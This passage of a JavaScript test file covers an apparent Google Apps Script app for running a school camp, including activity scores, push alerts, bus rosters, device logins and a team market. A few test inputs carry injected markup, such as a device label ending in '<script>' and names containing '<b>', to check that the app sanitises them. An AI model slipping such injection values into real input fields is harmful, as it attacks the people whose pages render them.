r=post({action:'actConfig',token:tCu});assert(r.activities.every(a=>a.com==='cultural')&&r.activities.find(a=>a.id==='bridge').groups.length===3,'the cultural supervisor: his activities, for both categories (3 groups)');
r=post({action:'actConfig',token:tH});assert(r.success&&r.activities.length===10&&r.canPublish,'the head sees all ten');
// match: the league, group A of grades 7-9
const M=(a,b,w,ga,gb,c)=>post({action:'actAdd',token:tSp,activity:'league',cat:'7-9',grp:'أ',data:{a,b,winner:w,ga,gb},clientId:c});
r=M('A','A','A',0,0,'x0');assert(!r.success&&r.code==='BAD_TEAMS','two different teams');
r=M('A','B','',0,0,'x1');assert(!r.success&&r.code==='NO_WINNER','a winner is required');
r=M('A','Z','A',0,0,'x2');assert(!r.success,'only the group teams');
assert(M('A','B','A',2,1,'m1').success&&M('C','D','D',0,3,'m2').success&&M('A','E','E',1,2,'m3').success&&M('C','F','C',4,0,'m4').success&&M('B','E','B',3,1,'m5').success&&M('D','F','D',2,0,'m6').success,'six matches entered');
r=M('A','B','A',2,1,'m1');assert(r.success&&r.repeated,'a resent result is not counted twice');
r=post({action:'actAdd',token:tCu,activity:'league',cat:'7-9',grp:'أ',data:{a:'A',b:'B',winner:'A'}});assert(!r.success&&r.code==='FORBIDDEN','another committee cannot enter here');
r=post({action:'actState',token:tSp,activity:'league',cat:'7-9',grp:'أ'});
const st=r.standings.rows;assert(r.success&&st[0].team==='D'&&st[0].pts===6&&st[0].place===1&&st[0].points===100,'table: D first (2 wins, 5 goals for), 100 points');
assert(st.find(x=>x.team==='F').place===6&&st.find(x=>x.team==='F').points===40,'F last: 40 points');
assert(r.entries.length===6&&r.status==='published','six results, on the screen at once');
// a mistake: undo it
const wrong=post({action:'actAdd',token:tSp,activity:'league',cat:'7-9',grp:'أ',data:{a:'E',b:'F',winner:'F'},clientId:'m7'});
r=post({action:'actVoid',token:tCu,id:wrong.id});assert(!r.success,'only its author or the head can undo it');
r=post({action:'actVoid',token:tSp,cref:'m7'});assert(r.success,'the author undoes it (by the phone id too)');
r=post({action:'actState',token:tSp,activity:'league',cat:'7-9',grp:'أ'});assert(r.entries.length===6,'back to six');
// no approval step: the screen has it as soon as it is saved
let fd=post({action:'feed',key:props.FEED_KEY});assert(fd.activities.latest.some(x=>x.activity==='دوري الفتية'&&x.rows[0].team==='D'),'the big screen shows it without any approval');
assert(!post({action:'actDecide',token:tH,activity:'league',cat:'7-9',grp:'أ',step:'publish'}).success,'there is no approval action any more');
{const x=M('A','B','B',0,0,'m8');assert(x.success,'the supervisor can still correct after it shows');assert(post({action:'actVoid',token:tSp,cref:'m8'}).success,'and undo');}
// places: whisper, 3/2/1
const P=(o,c)=>post({action:'actAdd',token:tSp,activity:'whisper',cat:'7-9',grp:'أ',data:{order:o},clientId:c});
r=P(['A','A'],'p0');assert(!r.success,'a team once per round');
assert(P(['B','A','C'],'p1').success&&P(['B','C','A'],'p2').success&&P(['E','D','F'],'p3').success,'rounds entered');
r=post({action:'actState',token:tSp,activity:'whisper',cat:'7-9',grp:'أ'});assert(r.standings.rows[0].team==='B'&&r.standings.rows[0].pts===6,'whisper: B 6 round points, first');
// number: weakest link -> bridge budget
const N=(act,t,v,c)=>post({action:'actAdd',token:tCu,activity:act,cat:'10-11',grp:'أ',data:{team:t,value:v},clientId:c});
r=N('bridge','A','abc','n0');assert(!r.success&&r.code==='BAD_VALUE','a number is required');
N('weakest','A',120,'w1');N('weakest','B',300,'w2');
N('bridge','A',12,'n1');N('bridge','B',18,'n2');N('bridge','C',18,'n3');N('bridge','A',15,'n4');
r=post({action:'actState',token:tCu,activity:'bridge',cat:'10-11',grp:'أ'});
const br=r.standings.rows;assert(br[0].place===1&&br[1].place===1&&br[0].points===100&&br.find(x=>x.team==='A').value===15&&br.find(x=>x.team==='A').place===3,'bridge: equal weights share 1st place; a corrected value replaces the old one');
assert(br.find(x=>x.team==='D').place===null&&br.find(x=>x.team==='D').points===0,'a team with no result has no place yet');
assert(r.budget&&r.budget.B===300&&r.budgetName==='الحلقة الأضعف','the bridge screen shows each team budget from the weakest link');
// totals and the big screen
r=post({action:'actTotals',token:tH});const t79=r.totals['7-9'];
{const d=t79.find(x=>x.label==='أ-D');assert(r.success&&d.pts.join()==='50,100'&&d.score===450&&d.max===600,'grades 7-9: D = average of its two activities (100 and 50) x 6 = 450 of 600');}
assert(r.totals['10-11'][0].score===500,'grades 10-11: weight 5 (up to 500)');
fd=post({action:'feed',key:props.FEED_KEY});
assert(fd.activities.latest.length>=2&&fd.activities.latest.some(x=>x.activity==='دوري الفتية'&&x.grp==='أ'&&x.rows[0].team==='D')&&fd.activities.totals['7-9'].rows.length===12,'the big screen gets the published results and the totals');
assert(!JSON.stringify(fd.activities).match(/sport1|acthead|مشرف/),'no staff names on the public screen');
assert(fd.activities.totals['7-9'].w===6&&fd.activities.totals['7-9'].rows.some(x=>x.pts.length===2&&x.acts.indexOf('دوري الفتية')!==-1),'the screen gets each team points per published activity (for the line, rank and heat scenes)');
{const oldK=props.FEED_KEY,k=post({action:'feedKeyCreate',token:tA});assert(k.success&&k.key.length>=60&&k.key!==oldK,'the admin makes a new display code from the app');assert(post({action:'feed',key:k.key}).success,'the new code opens the feed');assert(!post({action:'feed',key:oldK}).success,'the old code stops at once');assert(!post({action:'feedKeyCreate',token:tSp}).success,'only the admin can make the code');assert(!JSON.stringify(post({action:'listAudit',token:tA})||{}).includes(k.key),'the code is never written to the log');}
}
// the real sheet stores "7-9" / "10-11" as dates: everything must still count
{const tA=post({action:'login',username:'Admin',password:'pw-12345'}).token;const sh=book.ActEntries,i=sh.rows[0].indexOf('Cat'),as={'7-9':new Date(Date.UTC(2026,6,8,20)),'10-11':new Date(Date.UTC(2026,9,10,20))};
const before=post({action:'actTotals',token:tA}).totals;sh.rows.slice(1).forEach(r=>{r[i]=as[r[i]]||r[i];});
const V=(t,v)=>post({action:'actAdd',clientId:'d'+t,token:tA,activity:'bridge',cat:'10-11',grp:'أ',data:{team:t,value:v}});const q1=V('A',95);V('B',90);
{const L=(list,c)=>post({action:'actAdd',token:tA,activity:'bridge',cat:'10-11',grp:'أ',clientId:c,data:{list}}),n0=book.ActEntries.rows.length,p0=book.ActPublish.rows.length;
assert(L([{team:'A',value:95},{team:'Z',value:1}],'L0').code==='BAD_VALUE'&&L([{team:'A',value:1},{team:'A',value:2}],'L0').code==='BAD_VALUE'&&L([],'L0').code==='BAD_VALUE'&&book.ActEntries.rows.length===n0,'a wrong list saves nothing');
assert(L([{team:'A',value:95},{team:'B',value:90},{team:'C',value:1}],'L1').success&&book.ActEntries.rows.length===n0+3&&book.ActPublish.rows.length===p0+1,'all the teams in one request, one table');
assert(L([{team:'A',value:95},{team:'B',value:90},{team:'C',value:1}],'L1').repeated&&book.ActEntries.rows.length===n0+3,'the same list twice is taken once');
assert(post({action:'actVoid',token:tA,cref:'L1#C'}).success,'one team of the list can be undone');
assert(post({action:'actConfig',token:tA}).batch===true,'the page knows it may send a list');}
const now=post({action:'actTotals',token:tA}).totals['10-11'],a=now.find(x=>x.team==='A');
assert(q1.success&&a.acts.indexOf('جسر التحمل')!==-1&&a.pts.indexOf(100)!==-1,'grades 10-11 count although the sheet turned the category into a date');
const st=post({action:'actState',token:tA,activity:'league',cat:'7-9',grp:'أ'});assert(st.success&&st.entries.length>0,'the supervisor still sees the 7-9 entries');}
// ---- lock-screen alerts: doctor -> secretariat, approved exit -> gate
{
for(const k of Object.keys(cache))if(/^users|^evt_/.test(k))delete cache[k];
const PUSHED=[]; ctx.UrlFetchApp.fetchAll=reqs=>reqs.map(q=>{PUSHED.push(q.url);return{getResponseCode:()=>201,getContentText:()=>''};});
const tDoc=post({action:'login',username:'doc',password:'p7-12345'}).token, tSec=post({action:'login',username:'sec',password:'p6-12345'}).token, tSc=post({action:'login',username:'scout1',password:'sc-12345'}).token;
const pSec=post({action:'pushSubscribe',token:tSec,endpoint:'https://fcm.googleapis.com/fcm/send/SEC1',device:'x'}), pSc=post({action:'pushSubscribe',token:tSc,endpoint:'https://web.push.apple.com/SCOUT1',device:'x'});
assert(pSec.success&&pSc.success,'secretariat and scout phones registered');
const ro=post({action:'medRoster',token:tDoc}).roster, wd=post({action:'withdrawList',token:tSec}).withdrawals||[], stu=ro.find(x=>!wd.some(w=>w.studentId===x.id));
let r=post({action:'medClearCreate',token:tDoc,studentId:stu.id,note:'ولي الأمر في الطريق',clientId:'nt1'});assert(r.success,'doctor asks '+JSON.stringify(r));
assert(PUSHED.some(u=>/SEC1/.test(u))&&!PUSHED.some(u=>/SCOUT1/.test(u)),'the secretariat phone is alerted, not the gate');
r=post({action:'pushPeek',endpoint:'https://fcm.googleapis.com/fcm/send/SEC1',sk:pSec.sk});assert(r.success&&/طبيب/.test(r.title)&&r.body.includes(stu.name)&&/الطريق/.test(r.body)&&r.url==='custody.html','the alert says who and the note, opens the secretariat '+JSON.stringify(r));
PUSHED.length=0;
const mid=r&&post({action:'medClearList',token:tSec}).list.find(x=>x.studentId===stu.id&&x.status==='pending').id;
r=post({action:'medClearApprove',token:tSec,id:mid,guardian:'والد الطالب'});assert(r.success,'approved');
assert(PUSHED.some(u=>/SCOUT1/.test(u)),'the gate phone is alerted');
r=post({action:'pushPeek',endpoint:'https://web.push.apple.com/SCOUT1',sk:pSc.sk});assert(r.success&&/خروج طالب/.test(r.title)&&r.title.includes(stu.name)&&/والد الطالب/.test(r.body)&&r.url==='gate.html'&&!/الطريق/.test(JSON.stringify(r)),'gate alert: name + receiver, opens the gate, never the doctor note');
}
// ---- camp readiness + closing the camp by itself
{
for(const k of Object.keys(cache))if(/^users/.test(k))delete cache[k];
const tA=post({action:'login',username:'Admin',password:'pw-12345'}).token, tS=post({action:'login',username:'sup1',password:'p1-12345'}).token;
let r=post({action:'createUser',token:tA,username:'bk1',password:'Temp-1234',fullName:'مشرف أول',phone:'+968 9000-0001',assignedBus:'1',role:'supervisor',permissions:['checkin'],committees:[]});assert(r.success,'create a supervisor with a phone');
const ub=book.Users.rows.find(x=>x[0]==='bk1'),hdr=book.Users.rows[0];assert(ub[hdr.indexOf('Phone')]==='+96890000001','the phone is saved with the account');
post({action:'createUser',token:tA,username:'bk2',password:'Temp-1234',fullName:'مشرف ثان',assignedBus:'2',role:'supervisor',permissions:['checkin'],committees:[]});
// readiness
r=post({action:'readiness',token:tS});assert(!r.success,'readiness is not for everyone');
r=post({action:'readiness',token:tA});assert(r.success&&r.staff.total>5&&r.staff.signedIn>=2&&r.neverIn.some(x=>x.username==='bk2')&&r.buses.length>=1&&'ok' in r.sheet&&typeof r.resetPin==='boolean'&&/^2027-01-03T20:00/.test(r.close.at),'readiness: staff, who never signed in, buses, sheet check, PIN, closing 4 Jan 2027 (Muscat)');
assert(r.buses.find(x=>x.bus==='1').supervisors.length>=1,'bus 1 has its supervisors listed');
r=post({action:'updateUserAccess',token:tA,targetUsername:'lead',permissions:['dashboard','readiness'],committees:[]});const tL=post({action:'login',username:'lead',password:'p3-12345'}).token;
r=post({action:'readiness',token:tL});assert(r.success,'the administration can give «readiness» to the leader (or anyone)');
// closing the camp by itself
r=ctx.autoCloseCamp_();assert(r.skipped==='not yet','before 4 January nothing is closed');
book.Photos=book.Photos||{rows:[]};
post({action:'setResetPin',token:tA,pin:'123456'});
const now0=Date.now;ctx.Date.now=()=>new Date('2027-01-04T02:00:00+04:00').getTime();
r=ctx.autoCloseCamp_();ctx.Date.now=now0;
assert(r.closed&&r.disabled>=5,'on 4 January the nightly run closes the camp: '+r.disabled+' accounts disabled');
for(const k of Object.keys(cache))if(/^users/.test(k))delete cache[k];
r=post({action:'login',username:'bk1',password:'Temp-1234'});assert(!r.success,'a staff account cannot sign in after the camp');
r=post({action:'login',username:'Admin',password:'pw-12345'});assert(r.success,'the administrators still can (to export the reports)');
r=ctx.autoCloseCamp_(true);assert(r.skipped==='already','it runs once only');
assert(book.AuditLog.rows.some(x=>x[2]==='CAMP_CLOSED'),'audit: camp closed');
}
{ // one account = one device at a time
post({action:'createUser',token:post({action:'login',username:'Admin',password:'pw-12345'}).token,username:'oneDev',password:'od-12345',fullName:'جهاز',role:'supervisor',assignedBus:'1'});
const lgn=(d,u,pw)=>post({action:'login',username:u||'oneDev',password:pw||'od-12345',deviceId:d});
let a=lgn('devA');assert(a.success,'device A signs in');
let b=lgn('devB');assert(!b.success&&b.code==='ALREADY_IN'&&/جهاز آخر/.test(b.error),'device B is refused while A is in use (clear Arabic message)');
assert(lgn('devA').success,'the same device can sign in again');
assert(book.AuditLog.rows.some(x=>x[2]==='LOGIN_BLOCKED_OTHER_DEVICE'),'audit: blocked second device');
assert(lgn('devX','Admin','pw-12345').success&&lgn('devY','Admin','pw-12345').success,'administrators (manage) may use two devices');
const ts=lgn('devA').token;ctx.PropertiesService.getScriptProperties().setProperty('DEV_onedev','devA');
const u2=ctx.readSheetAsObjects_('Users');const rw=u2.rows.find(r=>r.Username==='oneDev');
ctx.setCellByColumnName_(u2.sheet,u2.headers,rw._rowNumber,'LastActivityAt',new Date(Date.now()-30*60000));ctx.clearUsersCache_&&ctx.clearUsersCache_();
b=lgn('devB');assert(b.success,'after the first device is idle (30 min) the second device may sign in');
assert(!post({action:'roster',token:ts}).success,'and the old device session is revoked');
}
{ // one supervisor, several buses ("1,2")
const TA=post({action:'login',username:'Admin',password:'pw-12345',deviceId:'adm'}).token;
let c=post({action:'createUser',token:TA,username:'twoBus',password:'tb-12345',fullName:'باصان',role:'supervisor',assignedBus:'1 و 2',permissions:['checkin']});
assert(c.success,'a supervisor can be given two buses ('+(c.error||'')+')');
assert(book.Users.rows.find(r=>r[0]==='twoBus')[5]==='1,2','stored as "1,2"');
assert(!post({action:'createUser',token:TA,username:'badBus',password:'bb-12345',fullName:'خطأ',role:'supervisor',assignedBus:'1,9',permissions:['checkin']}).success,'an unknown bus in the list is refused');
const L=post({action:'login',username:'twoBus',password:'tb-12345',deviceId:'tb'});assert(L.success&&L.assignedBus==='1,2','login carries both buses');
let r=post({action:'roster',token:L.token});assert(r.success&&r.needBus&&r.buses.map(b=>b.bus).join()==='1,2','without a chosen bus: he picks, only among his two');
r=post({action:'roster',token:L.token,bus:'2'});assert(r.success&&r.bus==='2'&&r.students.every(s=>s.bus==='2')&&r.buses.length===2,'bus 2 chosen: its students, and the switch list');
r=post({action:'roster',token:L.token,bus:'3'});assert(r.success&&r.needBus,'a bus that is not his: asked to pick again');
const ids=['1','2'].map(b=>{const q=post({action:'roster',token:L.token,bus:b});return q.students&&q.students[0]&&q.students[0].id;});assert(ids[0]&&ids[1],'both buses have students ('+ids.join()+')');
for(const id of ids.filter(Boolean)){const x=post({action:'scan',token:L.token,studentId:id,op:'board',method:'qr',clientId:'tb'+id});assert(x.success||x.code==='DUPLICATE','may record a student of either bus ('+id+': '+(x.code||'ok')+')');}
r=post({action:'busState',token:L.token,bus:'2'});assert(r.success&&r.bus==='2','bus state of the chosen bus');
r=post({action:'busState',token:L.token,bus:'7'});assert(r.success&&r.bus==='','another bus is never served');
const one=post({action:'login',username:'sup1',password:'p1-12345',deviceId:'s1x'});
if(one.success){r=post({action:'roster',token:one.token,bus:'2'});assert(r.success&&r.bus==='1','a one-bus supervisor still gets only his bus, whatever he sends');}
}
{ // the device label shown to the administrator
const TA=post({action:'login',username:'Admin',password:'pw-12345',deviceId:'adm2'}).token;
post({action:'createUser',token:TA,username:'devLbl',password:'dl-12345',fullName:'جهاز',role:'supervisor',assignedBus:'1',permissions:['checkin']});
const l=post({action:'login',username:'devLbl',password:'dl-12345',deviceId:'dv1',deviceInfo:'iPhone \u00B7 Safari<script>'});assert(l.success,'sign-in with a device label');
run('CacheService').getScriptCache().remove('staff_act');
const a=post({action:'staffActivity',token:TA});const me=(a.users||[]).find(u=>u.username==='devLbl');
assert(me&&me.device==='iPhone \u00B7 Safariscript','the administrator sees the device (cleaned of symbols): '+(me&&me.device));
post({action:'login',username:'devLbl',password:'dl-12345',deviceId:'dv1'});
}
{ // the leader's «today's programme» card reads the programme without student data
const TA=post({action:'login',username:'Admin',password:'pw-12345',deviceId:'adm3'}).token;
let r=post({action:'dayProgram',token:TA});assert(r.success&&Array.isArray(r.program),'the programme is readable by those who hold dashboard/admin');
const ts=post({action:'login',username:'devLbl',password:'dl-12345',deviceId:'dv1'}).token;r=post({action:'dayProgram',token:ts});assert(!r.success,'a bus supervisor cannot read it');
}
{ // go bus / return bus, teaching number, and the administrator's «change bus / with guardian»
const TA=post({action:'login',username:'Admin',password:'pw-12345',deviceId:'adm4'}).token,ts=post({action:'login',username:'devLbl',password:'dl-12345',deviceId:'dv1'}).token;
const clr=()=>{for(const k of Object.keys(cache))delete cache[k];},B=book.Bus.rows,H=B[0],n0=H.length,saved=book.Bus.rows.map(r=>r.slice()),leg=v=>{run('setSetting_')('BusLeg',v);clr();};
const cId=H.indexOf('Student ID'),cBus=H.indexOf('Bus number');
B.push(['7','طالب عادي','1','9703','','99990079'],['7','طالب باصين','1','9701','G7-9 Team 04','99990077'],['7','طالب ولي','2','9702','','99990078']);
for(const r of B)while(r.length<n0+2)r.push('');H[n0]='Return Bus';H[n0+1]='رقم التدريس';
const R=id=>B.find(r=>String(r[cId])===id);R('9701')[n0]=2;R('9701')[n0+1]='s1234';R('9702')[n0]='ولي الأمر';clr();
const see=(id,q)=>{const x=post({action:'lookup',token:TA,q:q||id}).results;return x.find(s=>s.id===id);};
leg('go');let a=see('9701');assert(a.bus==='1'&&a.back==='2'&&a.tid==='s1234','arrival: bus 1, the card says he returns on bus 2, teaching number shown');
assert(see('9701','S1234'),'found by his teaching number');assert(see('9702').back==='ولي الأمر'&&!see('9702').guardian,'comes by bus, returns with his guardian');
assert(see('9703').bus==='1'&&see('9703').back==='','an empty Return Bus = the same bus');
let ro=post({action:'roster',token:ts}).students.map(s=>s.id);assert(ro.includes('9701'),'arrival: on the roster of bus 1');
leg('back');a=see('9701');assert(a.bus==='2'&&a.back==='','return: bus 2');assert(see('9702').bus===''&&see('9702').guardian,'return: with his guardian, no bus');
ro=post({action:'roster',token:ts}).students.map(s=>s.id);assert(!ro.includes('9701'),'return: no longer on the roster of bus 1');
assert(!JSON.stringify(post({action:'roster',token:ts})).includes('9999'),'still no phone numbers');
leg('');{const S=run('readStages_')();assert(run('busLeg_')()===((S||[]).some(x=>x.dir==='out'&&!x.tripOnly&&x.startMs&&Date.now()>=Math.floor((x.startMs+144e5)/864e5)*864e5-144e5)?'back':'go'),'with no setting the date decides');}
{const RealNow=Date.now,keep=run('readStages_');ctx.readStages_=()=>[{dir:'in',startMs:Date.UTC(2026,11,30,10)},{dir:'out',tripOnly:true,startMs:Date.UTC(2027,0,1,4)},{dir:'out',startMs:Date.UTC(2027,0,2,5,30)}];
 Date.now=()=>Date.UTC(2027,0,1,19,59);assert(run('busLeg_')()==='go','Friday 23:59 Muscat: still the arrival buses (the trip exit does not count)');
 Date.now=()=>Date.UTC(2027,0,1,20,0);assert(run('busLeg_')()==='back','Saturday 00:00 Muscat: the return buses');Date.now=RealNow;ctx.readStages_=keep;clr();}
leg('go');
for(const x of ['busMove','busMoveFind'])assert(!post({action:x,token:ts,studentId:'9701',leg:'go',to:'2',q:'7'}).success,'a bus supervisor cannot use '+x);
let m=post({action:'busMove',token:TA,studentId:'9701',leg:'go',to:'2',reason:'طلب الأهل',clientId:'mv1'});assert(m.success&&m.note.includes('من باص 1 إلى باص 2')&&String(R('9701')[cBus])==='2','moved: written in the sheet with from / to');
assert(see('9701').bus==='2'&&see('9701').moved.includes('طلب الأهل'),'his card shows the move at once');
assert(post({action:'busMove',token:TA,studentId:'9701',leg:'go',to:'1',clientId:'mv1'}).repeated&&String(R('9701')[cBus])==='2','a repeated request changes nothing');
assert(post({action:'busMove',token:TA,studentId:'9701',leg:'go',to:'2'}).code==='SAME','the same bus is refused');assert(!post({action:'busMove',token:TA,studentId:'9701',leg:'go',to:'77'}).success,'an unknown bus is refused');
m=post({action:'busMove',token:TA,studentId:'9703',leg:'back',to:'guardian'});assert(m.success&&R('9703')[n0]==='ولي الأمر'&&String(R('9703')[cBus])==='1','only the return is changed to «with his guardian»');
const f=post({action:'busMoveFind',token:TA,q:''});assert(f.hasBack&&f.withGuardian.some(s=>s.id==='9703')&&f.withGuardian.some(s=>s.id==='9702')&&!JSON.stringify(f).includes('9999'),'the list of those with a guardian, without phones');
assert(f.movedList.length===2&&f.movedList.every(s=>s.moved)&&f.movedList.some(s=>s.id==='9701')&&!JSON.stringify(f.movedList).includes('9999'),'the list of moved students, without phones');
assert(post({action:'checkStudentSheet',token:TA}).report.notes.some(n=>n.includes('باص الرجوع')),'the sheet check reports the return buses');
for(const x of ['receptionFind','custodyFind','medFind','shirtFind','gateCheck'])assert((post({action:x,token:TA,q:'S1234'}).results||[]).some(s=>s.id==='9701'),x+': found by the teaching number of the passport');
const pl=post({action:'printList',token:TA}).students.find(s=>s.id==='9701');assert(pl.busGo==='2'&&pl.busBack==='2'&&pl.tid==='s1234','the print list carries both buses');
book.Bus.rows.length=0;saved.forEach(r=>book.Bus.rows.push(r));leg('');
}
{ // village market: coins from published points, buying with rules, undo
for(const k of Object.keys(cache))delete cache[k];
const A=post({action:'login',username:'Admin',password:'pw-12345'}).token;
post({action:'createUser',token:A,username:'mkt1',password:'mk-12345',fullName:'مشرف السوق',role:'supervisor',permissions:['actenter'],committees:[]});
post({action:'createUser',token:A,username:'mkthead',password:'mh-12345',fullName:'رئيس السوق',role:'supervisor',permissions:['actpublish'],committees:[]});
post({action:'createUser',token:A,username:'mktbus',password:'mb-12345',fullName:'مشرف باص',role:'supervisor',permissions:['checkin'],assignedBus:'1'});
const tB=post({action:'login',username:'mkthead',password:'mh-12345'}).token,tS=post({action:'login',username:'mkt1',password:'mk-12345'}).token;
if(book.MarketBuys)book.MarketBuys.rows.length=1;
let m=post({action:'marketState',token:tS});assert(m.success&&m.groups.length===3&&m.groups[2].teams.length===8&&m.items.length===30&&m.phase==='wed','market: three groups, eight teams for 10-11, thirty items');
const t0=m.groups[0].teams[0],t1=m.groups[0].teams[1];assert(t0.balance===26+t0.coins&&t0.coins<=25,'balance = 26 + coins');
assert(!post({action:'marketState',token:post({action:'login',username:'mktbus',password:'mb-12345'}).token}).success,'market: activity staff only');
{const R=book.PermissionsCatalog.rows,i=R.findIndex(x=>x[0]==='market'),old=i>0?R.splice(i,1)[0]:null;for(const k of Object.keys(cache))delete cache[k];const pk=post({action:'getCatalog',token:A}).permissions.filter(x=>x.key==='market');assert(pk.length===1,'a new permission shows even when the sheet does not have it yet');if(old)R.push(old);assert(post({action:'getCatalog',token:A}).permissions.filter(x=>x.key==='market').length===1,'and only once');}
assert(post({action:'createUser',token:A,username:'mktsell',password:'ms-12345',fullName:'بائع السوق',role:'supervisor',permissions:['market'],committees:[]}).success,'the market permission can be given');{const tM=post({action:'login',username:'mktsell',password:'ms-12345'}).token,q=post({action:'marketState',token:tM});assert(q.success&&q.canManage&&q.items.every(i=>i.stock===null),'market supervisor opens the market; no quantity is invented');assert(!post({action:'actConfig',token:tM}).success,'market supervisor: no points');
const MS=o=>post(Object.assign({action:'marketSet',token:tM},o)),st=()=>post({action:'marketState',token:tM});
assert(st().items.find(i=>i.key==='fan').left===null,'no quantity typed: no limit');
assert(!MS({add:{name:'بطانية',price:3,stock:''}}).success&&!MS({add:{name:'',price:3,stock:1}}).success&&MS({add:{name:'بطانية <b>',price:3,stock:1}}).success,'he adds an item of his own');
let it=st().items.find(i=>i.name==='بطانية b');assert(it&&it.price===3&&it.left===1&&!it.later,'it is in the list with its quantity');
assert(post({action:'marketBuy',token:tS,team:t0.key,item:it.key,clientId:'q1'}).success&&post({action:'marketBuy',token:tS,team:t1.key,item:it.key,clientId:'q2'}).code==='SOLD_OUT','sold until the quantity ends');
assert(MS({off:{key:it.key,off:true}}).success&&post({action:'marketBuy',token:tS,team:t1.key,item:it.key,clientId:'q3'}).code==='NOT_FOUND'&&st().items.find(i=>i.key===it.key).off,'a removed item is not sold');
assert(!MS({list:[{key:'fan',price:7,stock:'x'}]}).success&&!MS({list:[{key:'nope',price:7,stock:1}]}).success,'wrong numbers refused');
assert(!post({action:'marketSet',token:tS,list:[{key:'fan',price:7,stock:5}]}).success,'an activities supervisor sells only');
assert(MS({list:st().items.filter(i=>!i.off).map(i=>({key:i.key,price:i.price,stock:20}))}).success&&st().items.filter(i=>!i.off).every(i=>i.left<=20&&i.left>0),'all quantities saved together');
book.MarketBuys.rows.length=1;}
const B=(team,o,c)=>post(Object.assign({action:'marketBuy',token:tS,team,clientId:c},o));
let r=B(t0.key,{item:'plant'},'k1');assert(!r.success&&r.code==='CLOSED','later items are closed on Wednesday');
r=B(t0.key,{kit:true},'k2');assert(r.success&&r.balance===t0.balance-26,'the starting kit costs 26');
assert(B(t0.key,{kit:true},'k2').repeated,'the same press twice is taken once');
assert(B(t0.key,{kit:true},'k3').code==='KIT_TAKEN','one kit');
assert(B(t1.key,{item:'wood'},'k4').success&&B(t1.key,{item:'wood'},'k5').success,'a team may take the same item again');
assert(post({action:'marketSet',token:tS,phase:'open'}).success===false,'only the head changes the phase');
assert(post({action:'marketSet',token:tB,phase:'open'}).success&&post({action:'marketSet',token:tB,list:[{key:'tri',price:1,stock:1}]}).success&&post({action:'marketSet',token:tB,list:[{key:'bug',price:1,stock:5}]}).success,'head: phase, price and quantity');
assert(B(t1.key,{item:'tri'},'k6').success&&B(t1.key,{item:'bug'},'k7').success,'no limit on special items either');
assert(B(m.groups[0].teams[2].key,{item:'tri'},'k8').code==='SOLD_OUT','sold out');
assert(post({action:'marketSet',token:tB,list:[{key:'fan',price:999,stock:20}]}).success&&B(t1.key,{item:'fan'},'k9').code==='NO_COINS','not enough coins');
m=post({action:'marketState',token:tS});const b=m.buys.find(x=>x.team===t1.key&&x.items[0][0]==='tri');const before=m.groups[0].teams[1].balance;
assert(post({action:'marketVoid',token:tS,id:b.id}).success,'undo a purchase');
{const t2=()=>post({action:'marketState',token:tS}).groups[1].teams[0],k=t2().key,bal=t2().balance,C=(cart,c)=>post({action:'marketBuy',token:tS,team:k,cart,clientId:c});
assert(post({action:'marketSet',token:tB,list:[{key:'fan',price:7,stock:20},{key:'rope',price:2,stock:20}]}).success,'quantities for the basket');
assert(C([['fan',50]],'c1').code==='SOLD_OUT'&&C([['fan',0]],'c2').code==='BAD_VALUE'&&C([['rope',1],['rope',1]],'c3').code==='BAD_VALUE'&&t2().balance===bal,'a bad basket sells nothing');
const ok=C([['fan',1],['rope',3]],'c4');assert(ok.success&&t2().balance===bal-13&&t2().has.rope===3,'a basket with any quantity is sold at once and charged once');
assert(C([['fan',1],['rope',3]],'c4').repeated===true&&t2().balance===bal-13,'the same basket again is not charged twice');}
m=post({action:'marketState',token:tS});assert(m.groups[0].teams[1].balance===before+1&&m.items.find(i=>i.key==='tri').left===1,'coins and stock come back');
}
{ // between reception and the bus: excused, back, cleared by boarding
for(const k of Object.keys(cache))delete cache[k];
const A=post({action:'login',username:'Admin',password:'pw-12345'}).token;
post({action:'createUser',token:A,username:'exdesk',password:'ex-12345',fullName:'استقبال',role:'supervisor',permissions:['counter','checkin'],assignedBus:'1'});
const tk=post({action:'login',username:'exdesk',password:'ex-12345'}).token;
book.Bus.rows.push(['11','ط9801','1','9801','أحمر','99990000']);for(const k of Object.keys(cache))if(/^students/.test(k))delete cache[k];
const X=(o)=>post(Object.assign({action:'excuse',token:tk,studentId:'9801'},o));
const view=()=>post({action:'lookup',token:tk,q:'9801'}).results[0];
assert(X({op:'go',reason:'toilet'}).code==='NO_COUNTER','excused: only after reception');
assert(post({action:'counter',token:tk,op:'arrive',studentId:'9801',phone:'yes',passport:true}).success,'received');
assert(X({op:'go',reason:'  '}).success===false&&X({op:'go',reason:'toilet',clientId:'e1'}).success,'excused with a known reason');
X({op:'go',reason:'<b>نسي دواءه</b>'});assert(view().counter.excused.reason==='bنسي دواءه/b','typed reason kept, markup characters removed');X({op:'go',reason:'toilet'});
assert(view().counter.excused.reason==='toilet','the permission shows on his card');
assert(X({op:'back'}).success&&!view().counter.excused,'back again');
X({op:'go',reason:'guardian'});assert(view().counter.excused.reason==='guardian','excused again');
assert(post({action:'counter',token:tk,op:'undo',studentId:'9801'}).success&&!view().counter,'reception undone clears it');
post({action:'counter',token:tk,op:'arrive',studentId:'9801',phone:'yes',passport:true});
assert(post({action:'scan',token:tk,op:'board',studentId:'9801'}).success,'boards');
assert(post({action:'tempExit',token:tk,op:'out',studentId:'9801',reason:'toilet'}).success&&view().outWhy==='toilet'&&view().outTs>0,'off the bus: the reason and since when');
}
{ // the admin marks a bus arrived when the automatic arrival did not show
for(const k of Object.keys(cache))delete cache[k];
const A=post({action:'login',username:'Admin',password:'pw-12345'}).token;
const tk=post({action:'login',username:'exdesk',password:'ex-12345'}).token;
assert(post({action:'markArrived',token:tk,bus:'1'}).success===false,'arrived by hand: admin only');
assert(post({action:'markArrived',token:A,bus:'99'}).success===false,'arrived by hand: unknown bus refused');
assert(post({action:'markArrived',token:A,bus:'1'}).success,'arrived by hand');
assert(post({action:'busStatus',token:tk}).trip.status==='arrived','the supervisor sees the arrival');
}
// ==== The same bus numbers for two groups (Wednesday 7-11, Friday 4-6): every count is for the group travelling now ====
{
const clr=()=>{run('Object.keys(SHEET_MEMO_).forEach(function(k){delete SHEET_MEMO_[k];})');for(const k of Object.keys(cache))delete cache[k];};
delete book.Stages;run('SETUP_createStages')();clr();
const SH3=book.Stages.rows[0],row3=id=>book.Stages.rows.find(x=>x[0]===id),k3=n=>SH3.indexOf(n),H3=3600e3,mus3=ms=>new Date(ms+4*H3).toISOString();
